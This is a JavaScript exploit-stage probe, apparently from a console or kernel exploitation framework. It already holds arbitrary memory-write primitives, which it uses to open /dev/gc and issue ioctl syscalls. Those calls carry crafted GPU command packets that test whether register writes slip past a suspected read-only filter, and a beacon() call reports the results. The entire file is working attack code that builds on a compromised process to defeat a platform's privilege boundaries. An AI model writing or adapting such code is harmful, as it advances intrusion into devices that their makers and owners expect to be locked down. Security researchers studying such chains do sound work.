// probe362 — do GMC-space register writes actually work through our paths?
// GCR_SPARE (0x2807) is a scratch register: zero risk. Write it via
//   (a) SET_CONFIG_REG {0xc0016800, reg-0x2000, value}
//   (b) WRITE_DATA dst_sel=0 {0xc0033700, 0x00100000, reg, 0, value}
// and read back with COPY_DATA. If both stick, our earlier "aperture is
// read-only" conclusion was a readback/selector artefact, not a filter.
const FRAME = 0xc0488131, READ = 0x40108129, CLOSE = 0xc0088133;
const REG = 0x2807;
let P = 0, F = 0, C = 0, ro = 0, fd = -1;
let w1 = -2, v1 = 0, w2 = -2, v2 = 0, e = -9;
function zero(F) { for (let i = 0; i < 72; i++) write8(F + i, 0); }
function setframe(value) {
  zero(F);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
  write32(F + 0x3c, 0x00000000);
  write32(F + 0x04, 0xc0016800);
  write32(F + 0x08, REG - 0x2000);
  write32(F + 0x0c, value);
  write32(F + 0x10, 0xc0031000);
  write32(F + 0x1c, 0x00000000);
}
function wdframe(value) {
  zero(F);
  write32(F + 0x30, 0xc0021000);
  write32(F + 0x34, 0x80000000);
  write32(F + 0x38, 0x80000000);
  write32(F + 0x3c, 0x00000000);
  write32(F + 0x04, 0xc0033700);
  write32(F + 0x08, 0x00100000);
  write32(F + 0x0c, REG);
  write32(F + 0x10, 0x00000000);
  write32(F + 0x14, value);
  write32(F + 0x18, 0x00000000);
  write32(F + 0x1c, 0x00000000);
}
function copyframe() {
  zero(F);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000);
  write32(F + 0x0c, 0x00000000);
  write32(F + 0x10, REG);
  write32(F + 0x14, 0x00000000);
  write32(F + 0x18, 0x0000226e);
  write32(F + 0x1c, 0x00000000);
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  F = malloc(72); C = malloc(8); ro = malloc(16);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  globalThis.POC_ROUNDS = 8;
  globalThis.PROBE_OUTPUTS = [{ tag: 'r', addr: ro, length: 16 }];
}
function u64(x) { const s = native_context.stage.backing; return BigInt(stage_view.getUint32(x - s, true)) | (BigInt(stage_view.getUint32(x - s + 4, true)) << 32n); }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const FR = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: tag });
  const RD = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: tag });
  const CL = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: tag });
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) { setframe(0xdeadbeef); return [FR('set'), RD('flush'), CL('c1'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 2) { copyframe(); return [FR('copy1'), CL('c2'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 3) return [RD('r1'), { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 4) { wdframe(0xcafebabe); return [FR('wd'), RD('flush2'), CL('c4'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 5) { copyframe(); return [FR('copy2'), CL('c5'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 6) return [RD('r2'), { address: t.errno_fn, args: [], tag: 'errno' }];
  setframe(0x00000000);
  return [FR('restore'), RD('flush3'), CL('c7'), { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  if (R === 0) { fd = v[1] === null ? -1 : Number(BigInt.asIntN(64, v[1])); return false; }
  if (R === 1) { w1 = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1])); return false; }
  if (R === 2) return false;
  if (R === 3) { v1 = Number((u64(ro) >> 8n) & 0xffffffffn); return false; }
  if (R === 4) { w2 = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1])); return false; }
  if (R === 5) return false;
  if (R === 6) { v2 = Number((u64(ro) >> 8n) & 0xffffffffn); return false; }
  return true;
}
function poc_finish() {
  const h = (x) => '0x' + (x >>> 0).toString(16);
  beacon('P362', `fd=${fd}|set=${w1}|r1=${h(v1)}|wd=${w2}|r2=${h(v2)}`);
}
